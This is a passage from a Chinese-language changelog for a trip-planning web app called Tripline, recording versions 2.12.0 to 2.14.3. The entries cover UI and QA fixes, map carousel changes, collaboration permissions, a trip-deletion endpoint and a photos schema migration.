- 屬於 PR-P 的 follow-up 修補，PR-P portal 解決 stacking context 問題、PR-S 解決 z-index 數字問題，兩個一起才完整。
- verify gate: 122 files / 1026 tests pass。

## [2.14.3] - 2026-04-26

**PR-Q: TripsListPage 卡片 ... 菜單（共編 / 刪除）+ DELETE /api/trips/:id（V2-P7）**。User 指示：「行程列表 增加 … 顯示刪除與共編」。

### Added
- **`TripCardMenu` component**（`src/components/trip/TripCardMenu.tsx`）— kebab「...」 button + portal'd dropdown popover with「共編設定」 / 「刪除行程」 兩個 menuitem。click 用 stopPropagation 阻止穿透到 card click。Portal 到 body 避免 stacking context 衝突。
- **`'more-vert'` icon** — 三點垂直 SVG，trigger button 用。
- **`DELETE /api/trips/:id`**（`functions/api/trips/[id].ts`）— admin OR trip owner only（co-editor 即使在 trip_permissions 上也不能刪，destructive 操作必須 limit）。FK ON DELETE CASCADE 自動清掉 trip_days / trip_entries / trip_pois / trip_permissions / trip_docs / ideas / trip_requests 等所有相關 row。logAudit 留 snapshot。
- **`?sheet=<key>` URL param 支援**（`TripPage.tsx`）— card kebab 「共編」 點開後 navigate 到 `/trips?selected={id}&sheet=collab`，TripPage 在 initial-scroll effect 內讀 sheet 參數 + 自動 setActiveSheet（限定在 SHEET_TITLES 已知 keys）。

### Changed
- **`TripsListPage` 卡片結構** — 從 raw `<button>` 改 wrap 在 `<div className="tp-trip-card-wrap">` 內（`position: relative`），button + TripCardMenu 兩個 child。menu trigger 是 `position: absolute; top: 8px; right: 8px;` overlay。
- **`handleMenuDelete`** — confirm dialog → `apiFetchRaw('/trips/:id', { method: 'DELETE' })` → optimistic local state 移除（`setMyIds` + `setAllTrips`）→ 若該 trip 是當前 `?selected=`，clear URL param。錯誤狀態 toast：403「僅行程擁有者或管理者可刪除」、404「行程不存在」、其他「刪除失敗」。
- **`handleMenuCollab`** — `navigate('/trips?selected={id}&sheet=collab')`，user 一次到位看到共編 sheet。

### Internal
- TripsListPage 加 `<ToastContainer />` 給 delete 錯誤 / 成功訊息用（之前只有 TripPage 有，/trips landing 沒 mount）。
- TripCardMenu 用 `useLayoutEffect` 算位置 + `useEffect` 處理 Escape / click-outside（同 OverflowMenu pattern）。
- verify gate: tsc clean / functions tsc clean / 122 files / 1026 tests pass / 53 API files / 525 API tests pass。

## [2.14.2] - 2026-04-26

**PR-R: /map 6 點重組 — 控制條重排 + POI 卡 CTA 升級 + 點 POI 只顯示當天 polyline + 跳到行程真的能跳（QA round 6）**。User 截圖 5 點 + 第 6 點補。

### Changed
- **「全覽 / 我的位置」 pill bar 上移到選擇行程下方** — `.tp-global-map-actions` 從 `bottom: 100px` (mobile) 改 `top: 64px`（mobile）/ `top: 76px`（desktop）。視覺群組跟 trip switcher 接在一起。
- **POI 卡 grid layout 改右側 CTA chip** — `.tp-global-map-mobile-poi` 從垂直 stack 改 `grid-template-columns: minmax(0, 1fr) auto`，左 content（eyebrow / title / meta）+ 右「跳到行程」 chip。CTA 從 inline link 升級成 accent-fill button（`bg: accent` / `color: accent-foreground` / `radius: full`）。
- **POI 卡下移** — `bottom: 152px → 110px`，pill bar 已上移讓出空間，卡片貼緊 carousel 上緣。

### Added
- **點全覽自動關 POI** — `fitAll()` callback 同步 `setSelectedPinId(null)`，一鍵 reset 視角 + 關 detail card + 顯示全部 days polyline。
- **點 POI 只顯示當天 polyline** — 新 `displayPinsByDay` derived map：sleected pin 存在時 filter 到 `selectedDay.dayNum` only，沒選時還原 `resolved.pinsByDay`。Markers 不過濾，仍 render 全部 pins 避免 user 找不到別天景點。
- **跳到行程真的會 scroll 到該 stop** — Link 加 `state={{ scrollAnchor: 'entry-${id}' }}`（讓既有 useScrollRestoreOnBack hook 處理）+ TripPage 加 fallback：useEffect 讀 `?focus=` query 並 scroll 到 `[data-scroll-anchor="entry-${focus}"]`。雙保險：state 沒帶上時 query 那條也 work（user 直接貼 URL）。

### Internal
- TripPage 在既有 initial-scroll effect 加 focus 優先級分支（high > today > hash）。
- `displayPinsByDay` 用 `useMemo` derived，OceanMap 認 props，沒重 render 邏輯改動。
- verify gate: tsc clean / functions tsc clean / 122 files / 1026 tests pass / 53 API files / 525 API tests pass。

## [2.14.1] - 2026-04-26

**PR-P: NewTripModal portal 修底部無法操作 + 共編 entry 提升 discoverability（QA round 5）**。User 兩個截圖回報：modal 下方控制鍵被 bottom nav 蓋住無法 tap，且共編設定找不到。

### Fixed
- **NewTripModal 底部控制鍵被 bottom nav 蓋住** — `return createPortal(<div className="tp-new-modal-backdrop">…</div>, document.body)`，escape 任何 ancestor stacking context（AppShell scroll container / TripsListPage sheet 等）。z-index 60 backdrop 真正高過 sticky bottom nav (z-index 10)，mobile 下方「選日期 / 彈性日期」 segmented 跟其下的所有控制鍵全部可 tap。
- **共編設定 mobile 找不到入口** — embedded mode（`/trips?selected=` 由 TripsListPage 提供 chrome）把 TripPage 的 topbar + OverflowMenu kebab 都 hide 了，原本 user 完全沒有路徑進共編 sheet。新增 `.tp-trip-actions` 永遠 render 在 trip 主內容最上方（不分 noShell），裡面是「共編 + group icon」 chip 直接 `setActiveSheet('collab')`。

### Changed
- **`ACTION_MENU_GRID` 共編移到第一格** — mobile「更多」 sheet 第一張卡片就是共編，最顯眼位置。從 `[航班, 路線, 清單, 緊急, 備案, AI 建議, 共編, 切換行程, 外觀]` → `[共編, 切換行程, 航班, 路線, 清單, 緊急, 備案, AI 建議, 外觀]`。

### Internal
- `NewTripModal` 加 `import { createPortal } from 'react-dom'`，`return` 包成 `createPortal((<div…/>), document.body)`。jsdom 環境下 portal 同樣 work，1026 tests 全綠。
- `TripPage` 加 `import Icon from '../components/shared/Icon'`，新 `.tp-trip-action-chip` styling（accent hover 反白）+ JSX 一個 button。
- verify gate: tsc clean / 122 files / 1026 tests pass。

## [2.14.0] - 2026-04-26

**PR-O: 帳號頁簡化 + sidebar 管理 → trip 共編 IA 重組（V2-P7）**。User 指示 IA：「只保留帳號，登出移到最下方，原 sidebar 管理功能移到行程內做共編功能；一般帳號針對自己行程設定共編，admin 帳號可以對所有行程設定共編。」

### Added
- **`CollabSheet` component**（`src/components/trip/CollabSheet.tsx`）— 每個 trip 在 OverflowMenu 「更多 → 共編設定」 點開的 sheet。提供已授權成員 list + 新增 email + 移除 perm。reuse `usePermissions` hook + `apiFetchRaw` POST/DELETE。
- **`group` icon**（`src/components/shared/Icon.tsx`）— Material 風格人群 SVG，用於共編入口（OverflowMenu + ACTION_MENU_GRID）。
- **`'collab': '共編設定'`** 加入 `SHEET_TITLES` 與 `OVERFLOW_ITEMS`（settings group）+ `ACTION_MENU_GRID`（mobile bottom-nav 「更多」 sheet 顯示）。
- **`tests/unit/collab-sheet.test.tsx`** — empty tripId placeholder + populated load + add POST → reload 三個 smoke case。

### Changed
- **API: `/api/permissions` GET/POST/DELETE 從 admin-only 放寬為 admin OR trip owner**。新 helper `ensureCanManageTripPerms(context, auth, tripId)` 在 `permissions.ts` export，DELETE 端反查 `record.trip_id` 後驗證。一般 user 可管自己 owner 行程的共編；admin 仍對所有行程有權。
- **`SessionsPage` (帳號頁) 簡化** — heading 從「帳號設定 / 裝置管理、深淺模式與登出」 改為純「帳號 / {email}」。`.tp-account-actions` 中段 block 移除，改為 `.tp-account-footer` block 放在頁面**最下方**（device list + info banner 之後），裡面是深淺模式 toggle + 登出按鈕。
- **`DesktopSidebar` 拿掉「管理」 nav item** — `NAV_ITEM_MANAGE` const 移除，`isAdmin` prop 標 `@deprecated`（保留以避免 ConnectedSidebar 端 break）。

### Removed
- **`src/pages/AdminPage.tsx`** — admin 共編管理已搬進 CollabSheet，整檔刪除。
- **`tests/unit/admin-page.test.tsx`** — 對應 AdminPage 的 8 個 test 整檔刪除（被新 collab-sheet.test.tsx 3 個 case 替代，net -5 tests）。

### Deprecated
- `/admin` route → `Navigate to="/trips" replace`。typeing /admin 在 URL bar 會跳到行程列表（admin 從各 trip 的 OverflowMenu 進共編 sheet）。
- Cloudflare Access policy sync code（`addEmailToAccessPolicy` / `removeEmailFromAccessPolicy`）— V2-P6 cutover 後 CF Access 已移除，這些 best-effort sync 對非 admin 來說 env vars 不存在會 silent fail，無影響但屬 dead code。下個 sweep 可清。

### Internal
- `tests/unit/desktop-sidebar.test.tsx` — admin nav item 測試從「應該看到」改為「也不再看到」。
- `tests/unit/overflow-menu-divider.test.tsx` — 第三個 divider index 7 → 8（settings group 多 collab 一項）。
- `tests/unit/quick-panel.test.js` — OVERFLOW_ITEMS length 11 → 12，expected keys 加入 `'collab'`。
- verify gate: tsc clean / functions tsc clean / 122 files / 1026 tests pass / 53 API files / 525 API tests pass。

### 後續可加
- CollabSheet 加 role 切換（owner / editor / viewer）— 目前一律 'member'。
- CollabSheet 加擁有者標示（顯示 `trip.owner` 跟 trip_permissions list 區分）。
- CollabSheet 加離開行程按鈕（user 自己離開）— 目前只有 owner/admin 可移除別人。
- AdminDashboard 全 trip 視角（admin only）— 目前 admin 只能進單個 trip 的 collab sheet，沒有 cross-trip 視圖。

## [2.13.3] - 2026-04-26

**PR-N: 剩下 7 項 anti-slop HIGH 修正（hex hardcode → tokens, decorative emoji → Icon）**。User 直接也修指示，audit 9 項裡 PR-M 已清 3 項，本 PR 清剩 6 項 HIGH（IdeasTabContent / OceanMap / DayNav / TripsListPage / EntryActionPopover / InlineAddPoi）。

### Internal
- **`css/tokens.css`** — 新增 8 個 trip cover token（`--color-cover-{jp,kr,tw,other}-{from,to}`）含 light + dark 兩套；無 visual 改動，純把 hex 從 component code 抽出來。
- **DayNav.tsx** — 3 處 `color: #fff` → `var(--color-accent-foreground)`（active state day chip 文字 + weather chip + date label）。dark mode 自動 invert（accent-foreground 在暗色變 deep-cocoa）。
- **OceanMap.tsx** — pin active state `border-color: #fff; color: #fff` → token；polyline idle color `'#94A3B8'`（slate-400 cool grey）→ `'var(--color-line-strong, #C8B89F)'`（warm 跟 brand 對齊）。
- **IdeasTabContent.tsx** — danger button hover `#dc2626` → `var(--color-destructive)`，跟 `--color-warning` `--color-success` semantic 一致。
- **TripsListPage.tsx** — 4 個 `.tp-trip-cover-{jp,kr,tw,other}` gradient 改用新 cover token；2 處 `color: #fff` → `var(--color-accent-foreground)`。
- **EntryActionPopover.tsx** — `<p>⚠️ {pendingHint}</p>` → `<p><Icon name="warning" /><span>{pendingHint}</span></p>`，emoji 換 Icon system 既有 `warning` SVG。CSS `.tp-action-pending-note` 加 flex layout 對齊 icon。
- **InlineAddPoi.tsx** — `🤖 AI 幫我找` → `<Icon name="sparkle" />` + text；`✏️ 自訂景點` → `<Icon name="edit" />` + text。chip CSS 加 `.svg-icon` size。

### Anti-slop audit 進度
- HIGH 9 項：✅ 全清（PR-M 3 + PR-N 6）
- MED 1 項：DayArt.tsx 42 hex 待 PR-O 帶（決定要不要 SVG path color 也走 token，scope 較大）

### Verify gate
- tsc clean / 122 files / 1031 tests pass

## [2.13.2] - 2026-04-26

**PR-M: NewTripModal proof banner 移除 + emoji 清 + 底部 viewport 不被遮（QA round 4 + anti-slop sweep）**。User 截圖 2 點 + anti-slop audit 同檔 3 項一次帶。

### Removed
- **Hero social proof banner** — `.tp-new-hero-proof` JSX + CSS + `DEFAULT_TOTAL_TRIPS=1247` constant + `formatTripCount` helper + `totalTrips` prop。fake-stat anti-slop（「1,247 個行程已在 Tripline 上分享 / 平均規劃時間 8 分鐘」沒實際資料來源）+ user 截圖確認 mobile hero 太擠。
- **目的地 input 📍 emoji** — `.tp-new-dest-pin` span + 對應 padding-left 44px hack。anti-slop emoji 濫用（label「目的地」+ placeholder 已能清楚定位用途）。
- **月份 carousel emoji** — `MONTH_ICONS = ['❄️', '🌸', ...]` array + `MonthChoice.icon` field + `<span className="icon">` JSX。anti-slop emoji 濫用（月份數字本身已是強 semantic indicator，季節 emoji 是裝飾性 noise）。

### Fixed
- **Mobile modal 底部被 viewport / iOS home indicator 遮住** — `.tp-new-modal` 加 `max-height: calc(100dvh - 32px)`（dvh 對應 Safari URL bar 動態高度），`.tp-new-form` 改 `overflow-y: auto` + `min-height: 0` + `padding-bottom: max(24px, env(safe-area-inset-bottom, 24px))`。grid child `min-height: 0` 是讓 max-height 約束生效的關鍵（grid 預設 min-height auto 會撐爆）。

### Internal
- 對應 anti-slop audit 第 1、2、5 項（emoji 月份 / 📍 / fake stat）一次清，剩 6 項（PR-N 處理）。
- `.tp-new-flex-month .m` font-size: footnote → callout（emoji 拿掉後月份文字單獨 carry，需放大維持視覺權重）。
- `tests/unit/new-trip-modal.test.tsx` 兩個 social proof 測試改寫：`renders hero pane with eyebrow + headline copy` + `hero pane no longer renders social proof banner`。
- verify gate: tsc clean / 122 files / 1031 tests pass。

## [2.13.1] - 2026-04-26

**PR-L: /map 手機控制條微調 + marker click 顯示 POI 卡（QA round 3）**。User 標註截圖三個改動。

### Fixed
- **左下「全覽 / 我的位置」 pill bar** — mobile `.tp-global-map-actions` `bottom: 130px → 100px`，再往下靠 carousel 上緣 30px，視覺更緊湊不浪費空白。
- **右下 zoom 控制移到右上** — `<OceanMap zoomControlPosition="bottomright" />` → `topright`，避開手機底部 carousel + pill bar 區的擁擠，與 Apple Maps / Google Maps 手機版習慣一致。
- **點 marker 沒顯示 POI 資訊** — mobile（<1024px）desktop sheet pane 隱藏，原本 marker click 等於沒效果。新增 `.tp-global-map-mobile-poi` 浮動卡 render 在 carousel 上方（`bottom: 152px`），含 close 按鈕、`STOP NN` eyebrow、title h3、type/time/rating chips、`跳到行程 →` CTA。

### Internal
- 純 CSS 位移 + 一個 prop 改值 + 一個 JSX block + 對應 mobile-only CSS。desktop ≥1024px 行為 0 改動（sheet pane 維持）。
- 卡片 close 按鈕同時清掉 `selectedPinId`，與 marker 再次點擊行為一致。
- verify gate: tsc clean / 122 files / 1031 tests pass。

## [2.13.0] - 2026-04-26

**PR-K: 聊天訊息時間 + Timeline 拖拉排序 + iOS-style grip icon（3 個 feature）**。Round 2 user feedback 三個 feature 合一個 PR。

### Added
- **Chat 訊息時間** — `ChatMessage` 加 `createdAt?: string`，`rowToMessages` 從 `created_at`/`updated_at` 帶入。每個 bubble 下方 render `<time>` 元素：`HH:mm`（同日）或 `MM/DD HH:mm`（跨日）。font-size caption2 + muted color，user 對齊 right、assistant 對齊 left。
- **Timeline stop 拖拉排序** — `TimelineRail` 包 `DndContext` + `SortableContext`，每 row 用 `useSortable`。drag end → optimistic local order override + Promise.all PATCH 每個 entry 的 `sort_order = 新 index` → dispatch `tp-entry-updated` → refetch 拿 backend authoritative order。失敗 revert override。
- **`grip` icon (iOS-style)** — `Icon` registry 加 3 條水平線 icon（Apple Reminders/Lists drag affordance）。stroke-width 2 + linecap round。`.ocean-rail-grip` 32×32 button 在 row 左側 dot 旁，cursor grab/grabbing，hover accent，`touch-action: none` 阻止瀏覽器 swipe 接管。

### Internal
- `@dnd-kit/core` + `@dnd-kit/sortable` + `@dnd-kit/utilities` — 已在 deps，無新 dep。
- `useSortable({ id: entry.id, disabled: entry.id == null })` — 沒儲存的 row（local-only）不可拖。
- `PointerSensor` activation distance 8px — 避免誤觸 toggle expand。
- 拖拉 handle 跟 row click area 完全分離（grip button vs row button），無 click 衝突。
- verify gate: tsc clean / 122 files / 1031 tests pass。

### 後續可加
- Cross-day drag（拖到別天） — 目前 only same-day reorder。需要 day boundary drop targets 或 keyboard fly-to-day。
- Drag preview / overlay — 目前用 dnd-kit 預設 transform，可加 DragOverlay 顯示「拖拉中」 visual。
- Sort_order PATCH batching — 目前 N 個 entry N 個 PATCH，可加 bulk endpoint `/entries/reorder` 一次完成。

## [2.12.10] - 2026-04-26

**QA round 2 PR-J：TripPage mobile day-strip clip + 看地圖 chip 移除（2 fixes）**。手機 trip 詳情頁兩個 user feedback 改動。

### Fixed
- **手機 day-strip 被 URL bar 切到** — `.ocean-day-strip` mobile 加 `top: env(safe-area-inset-top, 0)` + `padding-top: 8 → 16px`。iOS Safari/Chrome URL bar 跟 sticky day cards 之間有自然 buffer，rounded top corner 不再被視覺切。
- **每日 hero「📖 看地圖」 chip 移除** — `DaySection.ocean-hero-chips` 拿掉 `<Link to={mapHref}>看地圖</Link>` chip 元素 + `Link` import。bottom nav 已有「地圖」 tab 入口，每天 hero 重複 chip 是 noise。

### Removed
- `tests/unit/day-section-map-link.test.tsx` — 整檔刪。test 是針對「看地圖 chip」 feature 的，feature 拿掉後 test stale。

### Internal
- 純 CSS + 1 JSX block 刪除 + 1 test file 刪除。verify gate: tsc clean / 122 files / 1031 tests pass（−4 stale tests）。
- `MAP_CHIP_STYLES` 內的 `.day-map-chip` CSS 留著（其他地方未必用，留 fallback；下個 sweep 可清）。

## [2.12.9] - 2026-04-26

**QA round 2 PR-I：/map mobile redesign per user feedback（4 changes）**。手機 /map QA 截圖 4 個 explicit 改動 — 化繁為簡。

### Fixed (per user mobile screenshot directives)
- **Header 簡化**：拿掉「Global Map」 eyebrow + `${pins} stops · ${days} days` meta，只留 trip dropdown。資訊在 sheet overview (PR-G) 已重複，header 太擠。
- **Mobile carousel 拿掉 eyebrow + title** — 「● 沖繩五日 · DAY 01 · 7 STOPS」 + 「點 marker 看詳情」 caption 重複又佔垂直空間，刪除。
- **Cross-day continuous scroll**：carousel 從 single-day filter 改 flatten 全部 pins。Day 1 最後 stop → Day 2 第一 stop 直接接續滑換。每 card eyebrow 加 `D{dayNum}·` prefix 標示所屬 day。
- **Active card border = `dayColor(dayNum)`**：active 卡片 border + 軟 box-shadow 用該 day 的 polyline 顏色。inactive 卡片 left-border 3px 同色 hint 該 stop 屬哪天。
- **Pill bar 往下靠**：mobile bottom 240 → 130（carousel 縮短後距離拉近）。
- **OceanMap cluster 完全 disable**（user 更正：「移除 cluster」）— `<OceanMap cluster={false} />` 在 GlobalMapPage 直接關掉 supercluster。每個 stop 顯示為個別 pin，無數字 bubble。`.ocean-map-cluster` styling 留 fallback（其他頁若再開可用），改 white bg + `line-strong` border 視覺。

### Removed
- `carouselDay` useMemo — cross-day flatten 後不再需要 single-day filter。

### Internal
- 純 JSX + CSS。verify gate: tsc clean / 1035 tests pass。
- mockup `/tmp/tripline-mockup-poi-edit.html` 沒 mobile carousel spec — 此 PR 依 user 直接 feedback（screenshot annotations）為 ground truth。
- 後續可加 unit test（cross-day carousel render + dayColor border）— 目前 GlobalMapPage 無 test 檔。

## [2.12.8] - 2026-04-26

**QA fix series PR-H: Supercluster radius tweak（2 issues）**。Map cluster bubble overlap in dense areas — bump radius 60→80 + maxZoom 15→16。

### Fixed
- **BUG-042 / 043 cluster overlap** — `OceanMap` `new Supercluster({ radius: 60, maxZoom: 15 })` → `{ radius: 80, maxZoom: 16 }`。dense areas（沖繩本島、東京）cluster 更 aggressive 避免疊在一起，user zoom in 一級拆開細節。

### Internal
- 1 行 config tweak。verify gate: tsc clean / 1035 tests pass。
- supercluster docs: https://github.com/mapbox/supercluster — radius default 40，maxZoom default 16。我們之前 60/15 太鬆。

## [2.12.7] - 2026-04-26

**QA fix series PR-G: /map default sheet content（2 issues）**。`/map` 桌機 right sheet pane 沒選 pin 時 99% 空白只有「點 marker」hint — 改成 trip overview（trip 名 + meta + day list with first-stop preview，每 day row 可點直接 setSelectedPinId 到該天首 pin）。

### Fixed
- **BUG-044 / 045 default sheet content** — `selectedPin == null && resolved` 時 render `.tp-global-map-sheet-overview`：
  - **header**：trip 名（title2）+ `${pins.length} stops · ${pinsByDay.size} days` meta
  - **day list**：每 day swatch dot（`dayColor(N)`）+ eyebrow `DAY 0X · N stops` + first-stop title preview。整 row click → `setSelectedPinId(pins[0].id)` 跳到該天第一個景點
  - **bottom hint**：「點地圖上的 marker 看單一景點詳情，線段是真實導航路線」 提示卡（`--color-secondary` bg）
  - 既有 「無 trip / 沒選 trip」 empty state 不變

### 暫緩到 PR-G2/G3
- BUG-005 right sheet auto-scroll — 需 PO 確認進入 trip 後預設 scroll 到 top 還是 active day
- BUG-008 警告卡文案 — 「美國村可能早於 AEON 北谷店 營業時間」 logic 需 PO 看
- BUG-009 trip embedded mode share — 需 share button design + URL pattern
- BUG-028 native date picker — 大 feature（custom datepicker library / build）
- BUG-042/043 map cluster overlap — Leaflet supercluster radius config 深調
- BUG-046 全覽/我的位置 + zoom 控制位置 — UX 決策需 user 確認

### Internal
- 純 JSX + CSS。verify gate: tsc clean / 1035 tests pass。
- 未加 unit test — `tests/unit/global-map-page.test.tsx` 不存在。可以後續補（new test 確認 default sheet renders + day click triggers）。

## [2.12.6] - 2026-04-26

**QA fix series PR-F: misc polish（4 issues）**。Theme toggle / month carousel / emoji alignment / mobile card title tooltip — 一輪 polish 收尾。

### Fixed
- **BUG-006 ThemeToggle active state** — pressed button 從 `shadow-sm` 升 `shadow-md + inset 1.5px accent border + accent-deep color`，跟 NewTripModal segmented (PR-B) 一致。
- **BUG-031 month carousel right-fade mask** — `.tp-new-flex-months` 加 28px gradient mask + 同 PR-A DayNav / PR-D mobile carousel pattern。
- **BUG-032 month emoji alignment** — `.tp-new-flex-month .icon` 從 16 → 18px + `display: block` + `height: 18px` 強制 baseline 對齊（active state 不偏移）。
- **BUG-037 mobile carousel title tooltip** — `.pc-title` 加 `title={pin.title}` HTML attribute，long names truncated 後 hover 看 full text。

### 暫緩
- BUG-022 popover heading z-index — 經分析非可重現 issue，skip。
- BUG-023 popover backdrop — mockup 規範無 backdrop，skip per mockup directive。
- BUG-036 mobile day strip mask — PR-A 已加（DayNav 桌機 + mobile 共用同 CSS），skip。

### Internal
- 純 CSS + 1 JSX attribute。verify gate: tsc clean / 1035 tests pass。

## [2.12.5] - 2026-04-26

**QA fix series PR-E: formatDuration 中文化（2 issues）**。Timeline rail / map carousel / lightbox 等多處共用 `formatDuration` helper，從 raw 「30m」「1h 30m」 改成中文「30 分鐘」「1 小時 30 分」 — 一處改 cover 4+ 顯示位置。

### Fixed
- **BUG-038 / 048 formatDuration i18n** — `src/lib/timelineUtils.ts` 改回傳：
  - 純分鐘：`${m} 分鐘`（例：30 → "30 分鐘"）
  - 純小時：`${h} 小時`（例：60 → "1 小時"）
  - 組合：`${h} 小時 ${m} 分`（例：90 → "1 小時 30 分"，組合場景去「鐘」更精簡）
- **`tests/unit/timelineUtils.test.ts`** — 4 個 case 同步更新預期值。

### 暫緩到 PR-E2
- BUG-008 警告卡 logic 「美國村可能早於 AEON 北谷店 營業時間（食品區 ~24:00）」 — 文案邏輯需 product owner 確認後才動 wording。

### Internal
- 無 component 改動 — pure helper signature 保持，只改實作。verify gate: tsc clean / 1035 tests pass。

## [2.12.4] - 2026-04-26

**QA fix series PR-D: Mobile map carousel + pill bar + trip switcher caret（3 issues）**。手機 /map 頁的 carousel overflow 視覺暗示、pill bar 跟 carousel 距離、trip switcher dropdown affordance — 三個 CSS-only fix。

### Fixed
- **BUG-039 mobile carousel right-fade mask** — `.tp-global-map-mobile-cards` 加 28px gradient mask 暗示「還有 stop 可水平滑」，比照 PR-A DayNav pattern。
- **BUG-040 pill bar 距離 carousel 加 gap** — mobile `.tp-global-map-actions` 從 `bottom: 220px` → `240px`，給 pill bar 跟 carousel 之間更明顯氣口（碰觸 risk↓）。
- **BUG-041 / 047 trip switcher caret affordance** — `.tp-global-map-trip-btn .caret` 從 12px / muted → 14px / accent / weight 700。「▾ 是 dropdown」 視覺權重出來。

### 暫緩到 PR-D2（cluster + default sheet content）
- BUG-042 cluster overlap：需要動 supercluster radius / map zoom config，比 CSS fix 大
- BUG-044 / 045 default sheet 99% 空白：需要新 component（trip overview / day stops list）+ 路由邏輯
- BUG-046 control 兩邊分開：UX 決策需確認後再動

### Internal
- 純 CSS。verify gate: tsc clean / 1035 tests pass。
- mockup `/tmp/tripline-mockup-poi-edit.html` `.mobile-poi-stack` + `.map-action-bar` spec 對齊。

## [2.12.3] - 2026-04-26

**QA fix series PR-C: TimelineRail action row 補齊 mockup 4 個 icon button（1 issue）**。依 mockup spec — 行內 expand 的 action row 應有「⛶ / ⎘ / ⇅ / 🗑 / ✕」5 個 button，prod 只有前 3 個。補完 🗑 + ✕。

### Fixed (per mockup spec)
- **BUG-012 action row 補 🗑 + ✕** — mockup `.actions` 4 個 iconbtn 全部補齊：
  - **🗑 delete**：DELETE `/api/trips/:id/entries/:eid`（既有端點）+ `window.confirm` 確認 + dispatch `tp-entry-updated`。`.is-danger` variant 用 `--color-priority-high-*` tokens 對齊 DESIGN.md semantic colors
  - **✕ collapse**：呼叫 `onToggle()` 把行收合，pure UI no API
  - 兩個 button 不論單天/多天 always 顯示，跟 ⎘/⇅ conditional on 多天 拆開

### Internal
- 無 test 變動 — 純 JSX + handler，既有 timeline-rail-inline-expand tests 仍 pass。verify gate: tsc clean / 1035 tests pass。
- 註解避坑：SCOPED_STYLES template literal 內註解禁用 backtick（會關閉 string）。

## [2.12.2] - 2026-04-26

**QA fix series PR-B: NewTripModal mockup-aligned polish + PR-A revert（5 issues）**。依 mockup `/tmp/tripline-newtrip-v1-split-hero-v2.html` spec 修 NewTripModal hero/form 的視覺缺漏。同時 retroactively review PR-A — swatch 14px 升級違反 mockup 12px spec，這版復原。

### Fixed (per mockup spec)
- **BUG-026 destination 📍 icon** — 加 `.tp-new-dest-wrap` + `.tp-new-dest-pin` 直接 lift mockup `.dest-input .pin` pattern。Input padding-left 14 → 44 騰出 icon 空間，icon Terracotta accent 色 + `pointer-events: none`。
- **BUG-027 summary 文案** — destination 空時顯示「請先輸入目的地」 取代「未選地點」（後者像 toggle option 而非 prompt）。
- **BUG-029 segmented active state 對比** — 從 `box-shadow: var(--shadow-sm)` 升級成 `var(--shadow-md) + inset 0 0 0 1.5px accent`。color 從 `--color-foreground` 改 `--color-accent-deep`，視覺權重翻倍。
- **BUG-030 stepper 字級** — `.tp-new-flex-num` 從 `--font-size-title` (1.75rem) 升 `--font-size-large-title` (2.125rem)。對齊 mockup `.flex-stepper .num` spec。`min-width` 56→64px 容納大字。

### PR-A retroactive review（per mockup directive）
- **swatch size 復原 12px** — PR-A 為解 BUG-020 visibility 而升 14px 違反 mockup spec。border opacity 從 0.08 → 0.10 增加 contrast，size 維持 mockup 12px。

### Internal
- 無 test 變動 — CSS + JSX visual fix。verify gate: tsc clean / 1035 tests pass。
- `修復時也要遵守 design md 和 mockup html` — user directive 2026-04-26。PR-B 起每個 fix 對 mockup HTML + DESIGN.md 比對後才寫。
- TS template literal 注意 — backtick 在 SCOPED_STYLES 註解內會關閉字串。改用單引號或 plain text。

## [2.12.1] - 2026-04-26

**QA fix series PR-A: sheet overflow root cause（4 issues）**。 prod adversarial QA 抓到 sheet pane 太窄導致 day strip / EntryActionPopover 全 overflow。一個 root cause 解 4 個 HIGH/MEDIUM bug。

### Fixed
- **BUG-002 / 007 sheet width** — `TripsListPage` 3-pane sheet 從 `min(420px, 32vw)` bump 到 `min(560px, 38vw)`。1440px viewport sheet 從 420 → 547，給嵌入的 TripPage day-strip + popover 喘息空間。main pane 從 780 → 653，3-col trip cards 仍 fit。
- **BUG-019 / 021 popover overflow** — `EntryActionPopover` 加 `max-height: min(calc(100vh - 120px), 480px)` + `overflow-y: auto`。「複製到時段」 select 不再被 viewport 截斷，day list 太長時 popover 內 scroll。
- **BUG-002 day strip 視覺暗示** — `DayNav` 加右側 32px linear-gradient mask + 顯示 `webkit-scrollbar` 3px thumb。user 一眼看到「還有 day 可水平捲」 affordance。
- **BUG-020 popover swatch 辨識度** — `.tp-action-swatch` 12px → 14px + 加 `border: 1px solid rgba(0,0,0,0.08)` hairline。day color 在小尺寸下看得更清楚。

### Internal
- 無 test 變動 — CSS-only fix。verify gate: tsc clean / 1035 tests pass。
- QA report 全文 `.gstack/qa-reports/qa-report-prod-2026-04-26-adversarial.md` (49 issues 共 6 個 PR 修)。

## [2.12.0] - 2026-04-26

**v2.10 Wave 3：pois.photos schema + StopLightbox photo carousel（PR6/3，最後一棒）**。
完成 V3 mockup 整合 — POI 詳情頁的「⛶ 放大檢視」 lightbox 從 PR3 的純 placeholder 升級為真實照片 carousel（◀ ▶ + 分頁點 + caption + attribution）。資料 schema + frontend 全完成；populate 照片內容（從 Wikimedia Commons 抓）走後續 admin script 跑。

### Migration
- **`migrations/0038_pois_photos.sql`** — `ALTER TABLE pois ADD COLUMN photos TEXT`。Nullable，JSON-encoded array of `{ url, thumbUrl?, caption?, source?, attribution? }`。
- **`migrations/rollback/0038_pois_photos_rollback.sql`** — `DROP COLUMN photos`（D1 / SQLite 3.35+ 支援）。

### Added
- **`PoiPhoto` type**（`src/components/trip/TimelineEvent.tsx`）— `{ url, thumbUrl?, caption?, source?, attribution? }`。
- **`TimelineEntryData.photos`** 欄位 — `PoiPhoto[] | null`，從 `pois.photos` JSON column parse 而來。
- **`mapDay.parsePhotos()`** 安全解析 — malformed JSON / non-array / 缺 url 的 item 都 fallback null（不 throw）。frontend 可放心 graceful。
- **StopLightbox photo carousel** — `entry.photos.length ≥ 1` 時 render 黑底大圖 + ◀ ▶ nav button + 底部分頁點 + caption + attribution（hyperlink 到 source）。空 / null → 維持原 placeholder。
- **鍵盤導航** — lightbox open + photos 存在時，`←` `→` 切換照片，`Esc` 關閉。
- **單張照片** 自動隱藏 nav button + pager dots（不 redundant UI）。

### Changed
- **API 自動 surface photos** — `functions/api/trips/[id]/days/_merge.ts` 用 `SELECT * FROM pois`，新欄位自動帶到 response。`json()` helper 不會深 parse JSON 字串，frontend 在 mapDay 處理。
- **`RawEntryPoi` interface** 加 `photos?: string | null`。

### Internal
- 新增 `tests/unit/stop-lightbox.test.tsx`（+10 case）：placeholder vs carousel 切換、thumbUrl 優先、caption + attribution + source link、prev/next 環繞、ArrowLeft/ArrowRight 鍵盤、單張隱藏 nav。
